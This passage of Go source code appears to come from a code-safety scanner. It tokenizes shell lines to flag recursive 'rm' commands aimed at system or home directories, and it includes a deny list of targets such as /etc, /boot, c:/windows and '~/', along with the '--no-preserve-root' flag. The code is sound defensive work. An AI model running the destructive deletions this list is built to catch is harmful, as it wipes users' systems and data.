	"/etc": true, "/usr": true, "/var": true, "/boot": true, "/bin": true, "/sbin": true, "/lib": true, "/opt": true,
	"/srv": true, "/system": true, "/users": true, "c:": true, "c:/windows": true, "c:/users": true}

// rm finds `rm` commands with a recursive flag and a destructive target.
func (cs *codeScan) rm(raw, l string, off int) {
	toks := wordSpans(l, shellBreaks)
	word := func(k int) string { return unquote(raw[toks[k][0]:toks[k][1]]) } // \rm, r\m and "rm" are rm
	for i := 0; i < len(toks); i++ {
		w := word(i)
		if w != "rm" && !strings.HasSuffix(w, "/rm") {
			continue
		}
		recursive, bad := false, false
		end := toks[i][1]
		j := i + 1
		for ; j < len(toks); j++ {
			a := word(j)
			// A command ends at a separator; a second "rm" starts a new one.
			// Each token is visited once, so the scan stays linear.
			if a == ";" || a == "&" || a == "|" || a == "rm" {
				break
			}
			end = toks[j][1]
			switch {
			case a == "--no-preserve-root":
				bad = true
			case a == "--recursive" || a == "-r" || a == "-R":
				recursive = true
			case strings.HasPrefix(a, "-") && !strings.HasPrefix(a, "--"):
				if strings.ContainsAny(a, "rR") {
					recursive = true
				}
			default:
				t := strings.Trim(a, `"'`)
				t = strings.TrimSuffix(t, "/*")
				if len(t) > 1 {
					t = strings.TrimRight(t, "/")
				}
				if t == "" {
					t = "/"
				}
				if rmTargets[t] || t == "~/" || strings.HasPrefix(t, "~/*") {
					bad = true
				}
			}
		}
		if recursive && bad {
			cs.add("recursive deletion of a system or home directory", codeSafetyScore, off+toks[i][0], off+end)
		}
		i = j - 1
	}
}

// wordBreaks marks the bytes that end a word in wordSpans: a wordEnd byte is
// dropped, and a wordOwn byte is a word of its own.
type wordBreaks [256]uint8

const (
	wordEnd = 1 + iota
	wordOwn
)

// newWordBreaks returns the breaks for the bytes in end and in own.
func newWordBreaks(end, own string) *wordBreaks {
	b := new(wordBreaks)
	for i := range len(end) {
		b[end[i]] = wordEnd
	}
	for i := range len(own) {
		b[own[i]] = wordOwn
	}
	return b
}

var (
	// spaceBreaks split free text at spaces and tabs (the package guard's
	// install arguments).
	spaceBreaks = newWordBreaks(" \t", "")
	// shellBreaks also split a command line at its operators: ";", "&" and
	// "|" are words of their own (they end a command), and "(", ")" and "`"
	// are dropped.
	shellBreaks = newWordBreaks(" \t()`", ";&|")
)

// wordSpans splits free text into words at breaks, and returns their byte
// spans, so a finding can point at the bytes it read (one tokenizer
// for code safety and the package guard).
func wordSpans(s string, breaks *wordBreaks) [][2]int {
	var out [][2]int
	start := -1
	for i := 0; i < len(s); i++ {
		k := breaks[s[i]]
		if k == 0 {
			if start < 0 {
				start = i
			}
			continue
		}
		if start >= 0 {
			out = append(out, [2]int{start, i})
			start = -1
		}
		if k == wordOwn {
			out = append(out, [2]int{i, i + 1})
		}
	}
	if start >= 0 {
		out = append(out, [2]int{start, len(s)})
	}
	return out
}
